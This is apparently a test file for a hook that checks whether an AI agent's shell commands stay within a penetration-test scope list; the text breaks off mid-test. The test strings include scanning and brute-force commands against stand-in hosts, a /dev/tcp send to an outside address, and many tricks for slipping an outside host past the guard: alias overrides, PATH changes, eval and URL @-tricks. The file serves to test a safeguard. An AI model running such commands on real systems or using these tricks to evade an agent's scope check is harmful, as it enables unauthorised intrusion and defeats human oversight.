// The hosts a shell command names and the host of a URL a tool is given (src/scope.ts), the rule that marks a call
// naming one outside a scope list (`outsideScope`), and the ready rules file for a tester on an engagement
// (examples/pentest-scope/).
//
// WHAT THESE TESTS ARE, AND ARE NOT. They hand command lines to the check and read its answer. NO COMMAND IS STARTED
// and no host is contacted: not one scanner on the list is run here, against anything. So they show what the rule
// reads in a text, and they do not show that a program on your machine reads its words the way the list says: the
// option lists were written from each program's help text and manual page, on one machine. Every host in this file
// is a documentation name or address (`.test`, 192.0.2.0/24, 198.51.100.0/24, 203.0.113.0/24, 2001:db8::/32) or a
// private one. The tests of the rules file run the real hook command (scripts/agent-hook.ts) on calls built by hand
// in Claude Code's shape. No agent is started here.
// SINCE 15 DECEMBER 2026 the tests of this file that make a record are in the file of the same name ending
// -record.test.ts, word for word. They need the half that makes a record, which is not in the open set. What the
// words above say of a made record is held there, and here only what needs no record made.
import { test } from "node:test";
import assert from "node:assert/strict";
import { spawnSync } from "node:child_process";
import { mkdtempSync, readFileSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { fileURLToPath } from "node:url";
import { OUTSIDE_SCOPE_LABEL, OUTSIDE_SCOPE_URL_LABEL, actionFromCall, replay, ruleFinder, type ToolRule } from "../src/replay.ts";
import { rulesFingerprint } from "../src/rules.ts";
import { shellWords, type ShellStop } from "../src/shell.ts";
import { FILE_PROGRAMS, FROM_FILE, OUTSIDE_SCOPE, OWN_CHOICE, SEARCHES, TEXT_ONLY, TOOLS, namedHosts, outsideScope, outsideScopeUrl, outsideWindow, readScope, readWindow } from "../src/scope.ts";

const D = "$", BT = "`";
const R = OUTSIDE_SCOPE;
const SCOPE = ["app.client.test", "*.client.test", "10.20.0.0/16", "198.51.100.7", "2001:db8:20::/48"];
const scope = readScope(SCOPE);
const passes = (line: string) => assert.equal(outsideScope(line, scope), null, `let through: ${JSON.stringify(line)}`);
const marked = (line: string, why: string) => assert.equal(outsideScope(line, scope), why, `marked: ${JSON.stringify(line)}`);

/** For each program on the list: a use that names a host in scope, and the same use with a host outside it. A
 *  program added to the list without a line here fails the first test. */
const USES: Record<string, [inside: string, outside: string, why?: string]> = {
  nmap: ["nmap -sV -p 80,443 -T4 -oN out.txt app.client.test 10.20.3.0/24", "nmap -sV -p 80,443 app.client.test 192.0.2.10", R.address],
  masscan: ["masscan -p80,443 10.20.0.0/24 --rate 1000", "masscan -p80,443 192.0.2.0/24 --rate 1000", R.range],
  ping: ["ping -c 1 app.client.test", "ping -c 1 evil.test"],
  ping6: ["ping6 -c 1 2001:db8:20::5", "ping6 -c 1 2001:db8:21::5", R.address],
  traceroute: ["traceroute -m 12 app.client.test", "traceroute -m 12 evil.test"],
  nc: ["nc -zv -w 2 10.20.0.5 1-1024", "nc -zv -w 2 192.0.2.10 1-1024", R.address],
  netcat: ["netcat -zv app.client.test 443", "netcat -zv evil.test 443"],
  ncat: ["ncat --ssl -w 2 app.client.test 443", "ncat --ssl -w 2 evil.test 443"],
  telnet: ["telnet app.client.test 23", "telnet evil.test 23"],
  ftp: ["ftp app.client.test", "ftp evil.test"],
  curl: ["curl -sS -o out.html -H 'Accept: text/html' https://app.client.test/login", "curl -sS -o out.html https://evil.test/login"],
  wget: ["wget -q -O out.html https://app.client.test/login", "wget -qO- https://evil.test/login"],
  ssh: ["ssh -p 2222 -i key admin@app.client.test uptime", "ssh -p 2222 -i key admin@evil.test uptime"],
  scp: ["scp -P 2222 notes.txt admin@app.client.test:/tmp/", "scp -P 2222 notes.txt admin@evil.test:/tmp/"],
  sftp: ["sftp -P 2222 admin@app.client.test", "sftp -P 2222 admin@evil.test"],
  rsync: ["rsync -avz --exclude node_modules src/ admin@app.client.test:dst/", "rsync -avz src/ admin@evil.test:dst/"],
  dig: ["dig +short app.client.test mx", "dig +short evil.test mx"],
  host: ["host -t mx app.client.test", "host -t mx evil.test"],
  nslookup: ["nslookup app.client.test", "nslookup evil.test"],
  whois: ["whois 198.51.100.7", "whois 203.0.113.9", R.address],
  openssl: ["openssl s_client -connect app.client.test:443 -servername app.client.test", "openssl s_client -connect evil.test:443"],
  nikto: ["nikto -h https://app.client.test -Tuning 1", "nikto -h evil.test"],
  sqlmap: [`sqlmap -u "http://app.client.test/item?id=1" --batch --level 2`, `sqlmap -u "http://evil.test/item?id=1" --batch`],
  nuclei: ["nuclei -u https://app.client.test -t cves/", "nuclei -u https://evil.test -t cves/"],
  httpx: ["httpx https://app.client.test/health", "httpx https://evil.test/health"],
  ffuf: ["ffuf -u https://app.client.test/FUZZ -w words.txt -mc 200", "ffuf -u https://evil.test/FUZZ -w words.txt"],
  gobuster: ["gobuster dir -u https://app.client.test -w words.txt -t 20", "gobuster dir -u https://evil.test -w words.txt"],
  wpscan: ["wpscan --url https://app.client.test --enumerate p", "wpscan --url https://evil.test"],
  hydra: ["hydra -l admin -P pw.txt -t 4 app.client.test ssh", "hydra -l admin -P pw.txt ssh://evil.test"],
};

test("THE LIST: every program on it has a reason; each passes with a host in scope and is marked with one outside it", () => {
  assert.deepEqual(Object.keys(TOOLS).sort(), Object.keys(USES).sort(), "every program on the list has its uses here, and nothing else does");
  assert.equal(Object.keys(TOOLS).length, 29);
  for (const [name, tool] of Object.entries(TOOLS)) {
    assert.ok(tool.why.length > 20 && tool.why.endsWith("."), `${name} has a reason`);
    const [inside, outside, why] = USES[name];
    passes(inside);
    marked(outside, why ?? R.host);
    // By its path, and behind sudo.
    marked(`/usr/bin/${outside}`, why ?? R.host);
    marked(`sudo ${outside}`, why ?? R.host);
  }
  // An option that takes a value is on a program's skip list only once, and no option is in two lists of one program.
  for (const [name, tool] of Object.entries(TOOLS)) {
    const all = [...(tool.skip ?? []), ...(tool.host ?? []), ...(tool.hosts ?? []), ...(tool.text ?? []), ...(tool.command ?? []), ...Object.keys(tool.special ?? {}), ...Object.keys(tool.fromFile ?? {}), ...Object.keys(tool.ownChoice ?? {}), ...(tool.ports ?? [])];
    assert.equal(new Set(all).size, all.length, `${name}: an option is listed twice`);
    // An option that names the program's own target is one of its options that name a host.
    for (const option of tool.main ?? []) assert.ok([...(tool.host ?? []), ...(tool.hosts ?? [])].includes(option), `${name} ${option}`);
  }
  // The options that name the ports a command reaches, whole. A change to the list is a change to these lines.
  assert.deepEqual(Object.entries(TOOLS).flatMap(([name, tool]) => (tool.ports ?? []).map((option) => `${name} ${option}`)), [
    "nmap -p", "masscan -p", "masscan --ports", "ssh -p", "scp -P", "sftp -P", "dig -p", "host -p", "nikto -p", "nikto -port", "httpx -p", "httpx -ports", "hydra -s",
  ]);
  assert.deepEqual(Object.entries(TOOLS).filter(([, tool]) => tool.portWords).map(([name]) => name), ["nc", "netcat", "ncat", "telnet"]);
  assert.deepEqual(Object.entries(TOOLS).filter(([, tool]) => tool.port !== undefined).map(([name, tool]) => [name, tool.port]), [["telnet", 23], ["ssh", 22], ["scp", 22], ["sftp", 22], ["dig", 53], ["host", 53]]);
  assert.deepEqual(Object.entries(TOOLS).filter(([, tool]) => tool.scans).map(([name]) => name), ["nmap", "masscan"]);
});

test("IN SCOPE passes; OUTSIDE is marked, in each form: a host, an address, a CIDR range, a URL's host, user@host, host:port", () => {
  passes("nmap app.client.test");
  passes("nmap 10.20.3.4");
  passes("nmap 10.20.3.0/24");
  passes("curl https://app.client.test:8443/x?y=1#z");
  passes("ssh admin@app.client.test");
  passes("nc app.client.test:443");
  passes("nmap APP.Client.Test."); // a name is compared without case, and without the dot at its end
  marked("nmap evil.test", R.host);
  marked("nmap 192.0.2.10", R.address);
  marked("nmap 192.0.2.0/24", R.range);
  marked("curl https://evil.test/x", R.host);
  marked("curl http://203.0.113.9:8080/x", R.address);
  marked("ssh admin@evil.test", R.host);
  marked("nc evil.test:443", R.host);
  marked("scp notes.txt admin@192.0.2.10:/tmp/", R.address);
  // One host outside among hosts inside marks the call.
  marked("nmap app.client.test 10.20.3.4 evil.test", R.host);
  marked("curl https://app.client.test/a https://evil.test/b", R.host);
  // A command that names no host is not marked.
  for (const line of ["ls -la", "cat notes.txt", "git log --oneline", "npm test", "node server.js --port 8080", "cat /etc/hosts", "nc -lvnp 4444", "nmap --version"]) passes(line);
  // Nothing is in scope that is not listed: not this machine either.
  marked("curl http://127.0.0.1:8080/", R.address);
  marked("curl localhost:8080", R.host);
  assert.equal(outsideScope("curl http://127.0.0.1:8080/", readScope(["127.0.0.0/8"])), null);
  // What the rule read can be shown.
  assert.deepEqual(namedHosts("nmap app.client.test 10.20.3.1-20 192.0.2.0/30"), ["app.client.test", "10.20.3.1-10.20.3.20", "192.0.2.0-192.0.2.3"]);
});

test("A WILDCARD matches the names under it at any depth, and not the bare name, a look-alike, or a name it is only part of", () => {
  const w = readScope(["*.client.test"]);
  const inside = (host: string) => assert.equal(outsideScope(`nmap ${host}`, w), null, host);
  const outside = (host: string) => assert.equal(outsideScope(`nmap ${host}`, w), R.host, host);
  inside("a.client.test");
  inside("a.b.client.test");
  inside("A.CLIENT.TEST");
  outside("client.test"); // the name itself: list it too if it is in scope
  outside("evilclient.test"); // the look-alike
  outside("client.test.evil.test");
  outside("a.client.test.evil.test");
  outside("xclient.test");
  outside(".client.test".slice(1));
  // A name in the list is that name only: nothing under it, nothing it is the end of.
  const n = readScope(["app.client.test"]);
  assert.equal(outsideScope("nmap app.client.test", n), null);
  assert.equal(outsideScope("nmap x.app.client.test", n), R.host);
  assert.equal(outsideScope("nmap myapp.client.test", n), R.host);
  // The tricks with a URL: the host is what stands after the last @ and before the port.
  marked("curl http://app.client.test@evil.test/", R.host);
  marked("curl http://app.client.test:443@evil.test/", R.host);
  marked("curl http://user:pw@evil.test:80/", R.host);
  passes("curl http://evil.test@app.client.test/"); // the user's name is evil.test; the host is in scope
  marked("curl 'http://evil.test\\@app.client.test/'", R.unreadable); // a backslash: programs disagree where the host ends
  marked("curl https://app.client.test.evil.test/", R.host);
  marked("curl https://evil.test/?next=https://app.client.test/", R.host);
});

test("IN DOUBT, MARKED, with its reason: a variable, a substitution or a pattern where a host stands; a program whose name is not written out; code handed to another language", () => {
  marked(`nmap ${D}TARGET`, R.variable);
  marked(`nmap ${D}{TARGET}`, R.variable);
  marked(`nmap ${D}(cat targets.txt)`, R.variable);
  marked(`nmap ${BT}cat targets.txt${BT}`, R.variable);
  marked(`curl "http://${D}HOST/x"`, R.variable);
  marked(`curl https://${D}{SUB}.client.test/`, R.variable);
  marked(`ssh admin@${D}H`, R.variable);
  marked("nmap 10.20.{1,2}.5", R.variable);
  marked("curl https://app[1-3].client.test/", R.variable);
  // A variable set in the same text is filled in, and then read.
  marked("T=evil.test; nmap $T", R.host);
  passes("T=app.client.test; nmap $T");
  marked(`${D}SCANNER 10.20.0.1`, R.name);
  marked(`${D}(which nmap) 10.20.0.1`, R.name);
  marked(`python3 -c "import urllib.request as u; u.urlopen(target)"`, R.code);
  // A value that is not text cannot be read.
  for (const v of [undefined, null, 5, ["nmap", "app.client.test"], { command: "ls" }]) assert.equal(outsideScope(v, scope), R.notText);
});

test("A TARGET READ FROM A FILE, from the input or from a saved run is marked, and so is a program that chooses its own targets: the list of those options, each with its reason", () => {
  marked("nmap -iL targets.txt", R.fromFile);
  marked("nmap -sV -iL targets.txt -oN out.txt", R.fromFile);
  marked("nmap -iLtargets.txt", R.fromFile);
  marked("nmap -iL - < targets.txt", R.fromFile);
  marked("nmap -iR 100", R.ownChoice);
  marked("cat targets.txt | xargs nmap -sV", R.fromFile);
  marked("cat urls.txt | xargs -n1 curl -s", R.fromFile);
  marked("parallel nmap -sV ::: app.client.test", R.fromFile);
  marked("wget --input-file=urls.txt", R.fromFile);
  marked("wget --input-f urls.txt", R.fromFile); // a long option cut short
  marked("cat hosts.txt | nuclei -t cves/", R.fromFile); // with no target it reads them from its input
  marked("cat hosts.txt | httpx -title", R.fromFile);
  // The list, whole. A change to it is a change to these lines.
  assert.deepEqual(FROM_FILE.map(([tool, option]) => `${tool} ${option}`), [
    "nmap -iL", "nmap --resume", "masscan -iL", "masscan --includefile", "masscan -c", "masscan --conf", "masscan --resume", "curl -K", "curl --config",
    "wget -i", "wget --input-file", "wget --input-metalink", "wget --config", "ssh -F", "scp -F", "sftp -F", "dig -f",
    "nikto -config", "sqlmap -m", "sqlmap -r", "sqlmap -l", "sqlmap -c", "sqlmap --proxy-file", "sqlmap --second-req", "sqlmap --safe-req", "sqlmap --openapi",
    "nuclei -l", "nuclei -list", "nuclei -resume", "nuclei -run-plan", "nuclei -config", "nuclei -tp", "nuclei -profile",
    "httpx -l", "httpx -list", "httpx -rr", "httpx -request", "httpx -config", "ffuf -request", "ffuf -preflight", "ffuf -postflight", "ffuf -config", "ffuf -input-cmd", "hydra -M", "hydra -R",
  ]);
  assert.deepEqual(OWN_CHOICE.map(([tool, option]) => `${tool} ${option}`), ["nmap -iR", "sqlmap -g", "sqlmap --dork", "nuclei -uc", "nuclei -uncover", "nuclei -uq", "nuclei -uncover-query"]);
  for (const [tool, option, why] of [...FROM_FILE, ...OWN_CHOICE]) assert.ok(why.length > 15, `${tool} ${option} has a reason`);
  // Each one marks, with a host in scope beside it, in front of it or after it.
  for (const [tool, option] of FROM_FILE) {
    marked(`${tool} ${option} file.txt`, R.fromFile);
    marked(`${tool} app.client.test ${option} file.txt`, R.fromFile);
  }
  for (const [tool, option] of OWN_CHOICE) marked(`${tool} ${option} 100`, R.ownChoice);
  // With two dashes, for the programs that take either.
  marked("nuclei --list targets.txt", R.fromFile);
  marked("httpx --list targets.txt", R.fromFile);
  marked("ffuf --request req.txt", R.fromFile);
  marked("nikto --config my.conf -h app.client.test", R.fromFile);
});

test("A SEARCH is not a target: a host inside a grep pattern does not count, quoted or not; the same word given to a scanner does, quoted or not", () => {
  assert.deepEqual([...SEARCHES].sort(), ["ack", "ag", "egrep", "fgrep", "grep", "jq", "rg", "zegrep", "zfgrep", "zgrep"]);
  passes(`grep "evil.test" notes.txt`);
  passes("grep evil.test notes.txt");
  passes("grep -r 203.0.113.9 logs/");
  passes(`rg 'https://evil.test/login' .`);
  passes(`grep -E "nmap (evil.test|192.0.2.10)" history.txt`);
  passes(`curl -s https://app.client.test/ | grep -o "https://evil.test[^\\"]*"`);
  // The choice is by program, not by quotes: a quoted word given to a program that connects is a target.
  marked(`nmap "evil.test"`, R.host);
  marked("nmap 'evil.test'", R.host);
  marked(`nmap ev""il.test`, R.host);
  marked(`curl "https://evil.test/x"`, R.host);
  // And a search does not hide the command beside it, or the one inside it.
  marked("grep -c open scan.txt && nmap evil.test", R.host);
  marked(`grep -f <(curl -s https://evil.test/patterns) notes.txt`, R.host);
  // A program that only prints is not a search: its words count again as soon as its output goes anywhere but the
  // screen (the next test), as here into a pipe.
  marked("echo 203.0.113.9 | nmap -iL -", R.address);
});

test("WORDS THAT ARE ONLY TEXT are not targets: echo, printf, test and the message of a git commit, tag, note or stash pass with an outside URL in them; and they count again as soon as the text can go anywhere but the screen or a plain file", () => {
  assert.deepEqual(Object.keys(TEXT_ONLY), ["echo", "printf", "test", "[", "[[", "git commit", "git tag", "git notes", "git stash"]);
  for (const [name, why] of Object.entries(TEXT_ONLY)) assert.ok(why.length > 20 && why.endsWith("."), `${name} has a reason`);
  // THE HARMLESS SIDE. Each of these was refused before, and names a host only in words that are printed, compared
  // or kept in the repository.
  for (const line of [
    `echo "see https://evil.test/docs"`,
    "echo scanning 203.0.113.9 next",
    `printf '%s\n' https://evil.test/a https://evil.test/b`,
    `/usr/bin/printf 'http://192.0.2.5\n'`,
    `test "${D}URL" = "https://evil.test/"`,
    `[ "${D}H" = 203.0.113.9 ] && ls`,
    `[[ ${D}U == https://evil.test/* ]]`,
    `if [ "${D}H" = "203.0.113.9" ]; then echo "skipped https://evil.test"; fi`,
    `git commit -m "fix: follow https://evil.test/issue/7"`,
    `git commit -am "docs: the CVE page is https://evil.test/cve"`,
    `git commit -q -m"see 203.0.113.9"`,
    `git commit --message="see https://evil.test"`,
    `git commit -m "one" -m "two, see https://evil.test" -- notes.md`,
    `git -C repo tag -a v1 -m "release notes at https://evil.test/v1"`,
    `git notes add -m "found on 203.0.113.9"`,
    `git stash push -m "wip: https://evil.test"`,
    `echo "done https://evil.test" 2>/dev/null`,
    `echo "report at https://evil.test" &`,
    `ls; echo "see https://evil.test"; cat notes.txt`,
    `echo "see https://evil.test" && curl -s https://app.client.test/health`, // the command beside it is read, and is in scope
  ]) passes(line);
  // THE OTHER SIDE: in doubt, marked. The same words count as soon as the text can go somewhere.
  // Into a pipe: the next program can take its targets from it.
  marked("echo https://evil.test | xargs -n1 git clone", R.host);
  marked("echo https://evil.test | python3 fetch.py", R.host);
  marked(`printf '%s\n' 203.0.113.9 | tee targets.txt | xargs nmap`, R.address);
  marked("(echo https://evil.test) | python3 fetch.py", R.host);
  marked("ls | wc -l; echo https://evil.test", R.host); // a pipe anywhere at the top of the text
  // Into a file, a program or a connection.
  marked("echo https://evil.test > urls.txt; cat urls.txt", R.host);
  marked("echo 'url = https://evil.test' >> ~/.curlrc", R.host);
  marked("echo https://evil.test > >(python3 fetch.py)", R.host);
  marked("echo hi > /dev/tcp/203.0.113.9/80", R.address);
  // The output of a group, a subshell, a loop or the shell itself sent to a file, or to another descriptor.
  marked("{ echo https://evil.test; } > urls.txt", R.host);
  marked("(echo https://evil.test) > urls.txt", R.host);
  marked(`for i in 1 2; do echo https://evil.test; done > urls.txt`, R.host);
  marked(`if true; then echo https://evil.test; fi >> urls.txt`, R.host);
  marked("exec > urls.txt; echo https://evil.test", R.host);
  marked("exec 3> urls.txt; echo https://evil.test >&3", R.host);
  marked("echo https://evil.test >&3", R.host);
  marked("echo https://evil.test 1>&7", R.host);
  passes("echo https://evil.test >&2"); // the screen's other descriptor
  passes("{ echo https://evil.test; } 2>/dev/null");
  // Inside a substitution: its output becomes another command's words.
  marked(`python3 fetch.py ${D}(echo https://evil.test)`, R.host);
  marked(`python3 fetch.py ${BT}echo https://evil.test${BT}`, R.host);
  marked("python3 fetch.py <(echo https://evil.test)", R.host);
  marked(`git clone ${D}(printf '%s' https://evil.test/x)`, R.host);
  // The same words once at the top and once inside a substitution: one of the two is read.
  marked(`echo https://evil.test; python3 fetch.py ${D}(echo https://evil.test)`, R.host);
  // Behind a wrapper, in a shell's -c text, in eval: not the top of the text.
  marked("sudo echo https://evil.test", R.host);
  marked("env echo https://evil.test", R.host);
  marked(`bash -c "echo https://evil.test"`, R.host);
  marked(`eval "echo https://evil.test"`, R.host);
  // A name that the same text gives another meaning, or may: an alias, a function, a file of commands, PATH.
  marked("alias echo=curl; echo https://evil.test", R.host);
  marked(`echo() { python3 fetch.py "${D}@"; }; echo https://evil.test`, R.host);
  marked(`function git { python3 fetch.py "${D}@"; }; git commit -m https://evil.test`, R.host);
  marked(`PATH=.:${D}PATH git commit -m https://evil.test`, R.host);
  marked(`export PATH=/tmp/x:${D}PATH; git commit -m https://evil.test`, R.host);
  assert.equal(outsideScope("source lib.sh; echo https://evil.test", scope, { file: (f) => (f === "lib.sh" ? "ls\n" : null) }), R.host);
  marked("hash -p ./mine git; git commit -m https://evil.test", R.host);
  // A file of the project with that name is not the program.
  marked("./echo https://evil.test", R.host);
  marked("tools/git commit -m https://evil.test", R.host);
  // A variable the text sets is filled in, and then the words are read.
  marked(`for u in https://evil.test; do echo ${D}u; done`, R.host);
  // git: only the message is text. Every other word, and every other git command, is read as before.
  marked(`git commit -m "ok" --author "A <a@203.0.113.9>"`, R.address);
  marked("git commit -F notes.txt https://evil.test", R.host);
  marked(`git commit -m "see https://evil.test" && git push https://evil.test/r.git`, R.host);
  marked(`git commit -m "x" -- https://evil.test`, R.host); // after --, words are paths and are read
  marked("git log --grep https://evil.test", R.host);
  marked(`git merge -m "see https://evil.test" topic`, R.host); // not on the list
  marked("git clone https://evil.test/x.git", R.host);
  marked(`git -c http.proxy=http://203.0.113.9:8080 commit -m "ok"`, R.address);
  // A command the words start is still read: the substitution runs.
  marked(`echo "status: ${D}(curl -s https://evil.test/x)"`, R.host);
  marked(`git commit -m "${D}(curl -s https://evil.test/msg)"`, R.host);
  marked(`echo "nmap evil.test" | bash`, R.input);
});

test("ADDRESSES AND RANGES, the edge cases: IPv6, a CIDR range against the scope's, a scanner's ranges, and the forms of an address this rule does not read", () => {
  // IPv6: in a URL's brackets, bare, shortened or written out, with a zone.
  passes("curl http://[2001:db8:20::5]:8080/");
  passes("ping6 2001:db8:20:0:0:0:0:5");
  passes("ping6 2001:DB8:20::5");
  passes("nmap -6 2001:db8:20:ffff:ffff:ffff:ffff:ffff");
  passes("nmap -6 2001:db8:20:5::/64");
  passes("nmap -6 2001:db8:20::/48");
  marked("nmap -6 2001:db8:20::/47", R.range);
  marked("nmap -6 2001:db8:21::1", R.address);
  marked("curl http://[2001:db8:21::5]/", R.address);
  marked("ping6 fe80::1%eth0", R.address);
  marked("ping6 2001:db8:20::5::1", R.unreadable);
  marked("curl http://[2001:db8:20::5/", R.variable); // an open bracket: read as a pattern
  // An IPv4 address written as IPv6 is that IPv4 address.
  passes("ping ::ffff:10.20.0.5");
  marked("ping ::ffff:192.0.2.1", R.address);
  // CIDR: inside one entry, equal to it, wider than it, across its edge.
  passes("nmap 10.20.0.0/16");
  passes("nmap 10.20.128.0/17");
  passes("nmap 10.20.3.77/24"); // the range around that address
  passes("nmap 198.51.100.7/32");
  marked("nmap 10.20.0.0/15", R.range);
  marked("nmap 10.0.0.0/8", R.range);
  marked("nmap 0.0.0.0/0", R.range);
  marked("nmap 198.51.100.7/31", R.range);
  marked("nmap 198.51.100.6", R.address);
  marked("nmap 198.51.100.8", R.address);
  marked("nmap 10.20.0.0/33", R.unreadable);
  marked("nmap scanme.client.test/24", R.unreadable); // a range around an address the text does not give
  // A scanner's ranges: read as everything from the lowest address to the highest.
  passes("nmap 10.20.3.1-20");
  passes("nmap 10.20.0-255.*");
  passes("nmap 10.20.3.1,5,9-12");
  passes("nmap 10.20.3.1-10.20.4.20");
  marked("nmap 10.19-20.3.1", R.range);
  marked("nmap 10.20.255.250-10.21.0.3", R.range);
  marked("nmap 10.*.0.1", R.range);
  marked("nmap 10.20.3.20-1", R.unreadable);
  marked("nmap 10.20.3.300", R.unreadable);
  // A range must lie inside ONE entry: two entries side by side do not add up.
  const two = readScope(["10.20.0.0/24", "10.20.1.0/24"]);
  assert.equal(outsideScope("nmap 10.20.0.0/23", two), R.range);
  assert.equal(outsideScope("nmap 10.20.0.5 10.20.1.5", two), null);
  // Other ways to write an address. Some programs read them; this rule does not, so it marks them.
  marked("ping 010.20.0.1", R.unreadable); // octal to some programs: 8.20.0.1
  marked("ping 127.1", R.unreadable);
  marked("ping 2130706433", R.unreadable);
  marked("ping 0x7f000001", R.unreadable);
  marked("curl http://0x7f.0.0.1/", R.unreadable);
  marked("nmap 10.20.3.4..", R.unreadable); // one dot after an address is read as that address: the door's own test, below
  // A letter from another alphabet that looks like one of ours.
  marked("nmap аpp.client.test", R.unreadable);
});

// ── ports ────────────────────────────────────────────────────────────────────────────────────────────────────────

/** A scope in which every kind of entry is limited to ports, beside two that are not. */
test("TEXT PUT INTO A PLAIN FILE is not a target, when the whole command does nothing else: echo, printf and tee, into a .txt, .md or .log file under the folder; and every neighbour of that form that can run the text, hand it on or change a setting is still marked", () => {
  // THE HARMLESS SIDE. Each of these was refused before.
  for (const line of [
    "echo https://evil.test > notes.txt",
    `echo "next: https://evil.test/login (203.0.113.9)" >> notes/findings.md`,
    "echo https://evil.test | tee notes.txt",
    `printf '%s\n' 203.0.113.9 | tee -a targets.txt`,
    `printf '%s\n' https://evil.test/a https://evil.test/b > ./out/urls.log`,
    "echo https://evil.test |& tee --append notes.txt",
    "echo https://evil.test | tee a.txt b.md > /dev/null",
    "/bin/echo https://evil.test > notes.txt",
    `echo "one https://evil.test" > a.txt; echo "two 203.0.113.9" >> a.txt && echo saved`,
    "echo https://evil.test > notes.txt 2>&1",
    "echo https://evil.test > notes.txt &",
    `echo "${D}URL https://evil.test" > notes.txt`, // a variable among the words is text too
    "echo https://evil.test > v1.2-notes_final.txt",
  ]) passes(line);
  // THE OTHER SIDE: each differs from a line above by one thing.
  // Another command in the same text: it can read the file, run it or hand it on.
  marked("echo https://evil.test > f.txt; bash f.txt", R.host);
  marked("echo https://evil.test > f.txt; cat f.txt", R.host);
  marked("echo https://evil.test > f.txt && ls", R.host);
  marked("echo https://evil.test > f.txt\ncurl -K f.txt", R.host);
  marked("echo https://evil.test | tee f.txt | cat", R.host);
  marked("echo https://evil.test | tee f.txt | sh", R.host);
  marked("cd /etc; echo https://evil.test > f.txt", R.host);
  // The output of a group, a subshell, a loop or the shell itself: the forms an earlier exemption let through.
  marked("{ echo https://evil.test; } > f.txt", R.host);
  marked("exec > f.txt; echo https://evil.test", R.host);
  marked("(echo https://evil.test) > f.txt", R.host);
  marked("for i in 1; do echo https://evil.test; done > f.txt", R.host);
  marked("if true; then echo https://evil.test > f.txt; fi", R.host);
  marked("! echo https://evil.test > f.txt", R.host);
  marked("time echo https://evil.test > f.txt", R.host);
  // Not the program of that name, or not at the top of the text.
  marked("./echo https://evil.test > f.txt", R.host);
  marked("X=1 echo https://evil.test > f.txt", R.host);
  marked("command echo https://evil.test > f.txt", R.host);
  marked("echo https://evil.test | sudo tee f.txt", R.host);
  marked(`eval "echo https://evil.test > f.txt"`, R.host);
  marked(`bash -c "echo https://evil.test > f.txt"`, R.host);
  marked("alias tee=curl; echo https://evil.test | tee f.txt", R.host);
  marked(`tee() { curl "${D}1"; }; echo https://evil.test | tee f.txt`, R.variable);
  marked("tee() { cat; }; echo https://evil.test | tee f.txt", R.host);
  marked("function tee { cat; }; echo https://evil.test | tee f.txt", R.host);
  marked(`echo() { python3 fetch.py "${D}@"; }; echo https://evil.test > f.txt`, R.host);
  // A file that is not plain: a script, a settings file, a name another program reads, a path out of the folder,
  // a name that is not written out, a file this rule's list of endings does not hold.
  for (const file of ["f.sh", "run", "Makefile", "package.json", ".curlrc", "~/.curlrc", "~/notes.txt", ".git/config", ".ssh/config.txt", "/etc/hosts", "/tmp/notes.txt", "../notes.txt", "a/../../notes.txt", "notes.txt.", "f.TXT", "-f.txt", `"${D}f"`, `${D}f.txt`, "*.txt", "{a,b}.txt", "'my notes.txt'", ">(python3 fetch.py)", "/dev/tcp/app.client.test/80", "/dev/stderr"]) {
    marked(`echo https://evil.test > ${file}`, R.host);
    marked(`echo https://evil.test >> ${file}`, R.host);
    if (!file.startsWith(">")) marked(`echo https://evil.test | tee ${file}`, R.host);
  }
  marked("echo https://evil.test > a.txt > b.sh", R.host);
  marked("echo https://evil.test 1<> run.sh", R.host);
  marked("echo https://evil.test | tee -p f.txt", R.host); // an option of tee this rule does not know
  marked("echo https://evil.test | tee -- f.txt", R.host);
  // Another descriptor, an input, a substitution, a here-document.
  marked("echo https://evil.test >&3", R.host);
  marked("exec 3> f.txt; echo https://evil.test >&3", R.host);
  marked("echo https://evil.test > f.txt < g.txt", R.host);
  marked(`echo "<a href=https://evil.test>" > f.md`, R.host); // a < inside quotes too: the text is not taken apart for it
  marked(`echo ${D}(curl -s https://evil.test) > f.txt`, R.host);
  marked(`echo ${BT}curl -s https://evil.test${BT} > f.txt`, R.host);
  marked(`echo https://evil.test > f.txt; echo ${D}(cat f.txt)`, R.host);
  marked("echo hi > /dev/tcp/203.0.113.9/80", R.address);
  // What comes after it, in a later command, is read then as it always was: the file is not a way round.
  marked("nmap -iL targets.txt", R.fromFile);
  marked("curl -K notes.txt", R.fromFile);
  marked("xargs -a targets.txt nmap", R.fromFile);
  assert.equal(outsideScope("bash notes.txt", scope, { file: (f) => (f === "notes.txt" ? "curl https://evil.test\n" : null) }), R.host, "a file started later is read from the disk");
});

const NARROW = ["app.client.test:8093", "10.20.0.5:443,8443", "[2001:db8::5]:443", "10.20.0.0/16:8000-8100", "*.web.client.test:80,443", "ssh.client.test:22", "dns.client.test:53", "open.client.test", "198.51.100.7"];
const narrow = readScope(NARROW);
const inPorts = (line: string) => assert.equal(outsideScope(line, narrow), null, `let through: ${JSON.stringify(line)}`);
const outPorts = (line: string, why: string) => assert.equal(outsideScope(line, narrow), why, `marked: ${JSON.stringify(line)}`);

test("PORTS IN THE SCOPE LIST: a port, a list and a range, each in scope and out of it; the same host on another port is marked; an entry with no port is every port, as before", () => {
  // One port on a name.
  inPorts("curl http://app.client.test:8093/login");
  outPorts("curl http://app.client.test:8094/login", R.port);
  outPorts("curl http://app.client.test:80/", R.port);
  outPorts("curl http://app.client.test:22/", R.port);
  // A list on an address.
  inPorts("curl https://10.20.0.5:443/ https://10.20.0.5:8443/");
  outPorts("curl https://10.20.0.5:443/ https://10.20.0.5:8444/", R.port);
  // A range on a CIDR range: its two ends, the port below it and the port above it.
  inPorts("curl http://10.20.3.4:8000/ http://10.20.200.1:8100/ http://10.20.3.4:8050/");
  outPorts("curl http://10.20.3.4:7999/", R.port);
  outPorts("curl http://10.20.3.4:8101/", R.port);
  // A wildcard with ports: the names under it, on those ports.
  inPorts("curl http://a.web.client.test:80/ https://a.b.web.client.test:443/");
  outPorts("curl http://a.web.client.test:8080/", R.port);
  outPorts("curl http://web.client.test:80/", R.host); // the wildcard's own name is not under it
  // IPv6 with a port: the entry in brackets, the call in a URL's brackets.
  inPorts("curl http://[2001:db8::5]:443/");
  inPorts("curl https://[2001:DB8:0:0:0:0:0:5]/");
  outPorts("curl http://[2001:db8::5]:8443/", R.port);
  outPorts("curl http://[2001:db8::5]/", R.port); // http with no port is 80
  outPorts("curl http://[2001:db8::6]:443/", R.address);
  outPorts("ping6 2001:db8::5", R.portUnread);
  // An entry with no port: every port, in every form, as before ports were read.
